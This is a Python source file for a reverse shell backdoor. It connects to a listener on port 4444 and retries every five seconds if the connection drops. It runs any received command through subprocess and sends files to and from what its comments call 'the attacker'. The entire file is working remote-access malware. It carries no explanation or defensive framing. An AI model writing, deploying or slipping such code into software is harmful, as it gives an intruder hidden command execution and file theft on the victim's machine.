import socket
import subprocess
import os
import time

while True:
    try:
        client = socket.socket()
        client.connect(("127.0.0.1", 4444))

        while True:
            command = client.recv(1024).decode()

            if command.lower() == "exit":
                client.close()
                exit()

            # DOWNLOAD (send file to attacker)
            if command.startswith("download "):
                filename = command.split(" ", 1)[1]

                try:
                    with open(filename, "rb") as f:
                        data = f.read()
                    client.send(data + b"<END>")
                except Exception as e:
                    client.send(f"ERROR: {str(e)}".encode() + b"<END>")
                continue

            # UPLOAD (receive file from attacker)
            if command.startswith("upload "):
                filename = command.split(" ", 1)[1]

                data = b""
                while b"<END>" not in data:
                    data += client.recv(4096)

                file_data = data.replace(b"<END>", b"")

                with open(filename, "wb") as f:
                    f.write(file_data)

                client.send(b"Upload complete<END>")
                continue

            # CD handling
            if command.startswith("cd "):
                path = command[3:].strip()
                path = os.path.expanduser(path)

                try:
                    os.chdir(path)
                    output = os.getcwd()
                except Exception as e:
                    output = str(e)

                client.send(output.encode() + b"<END>")
                continue

            # NORMAL COMMAND
            try:
                output = subprocess.getoutput(command)
            except Exception as e:
                output = str(e)

            client.send(output.encode() + b"<END>")

    except:
        time.sleep(5)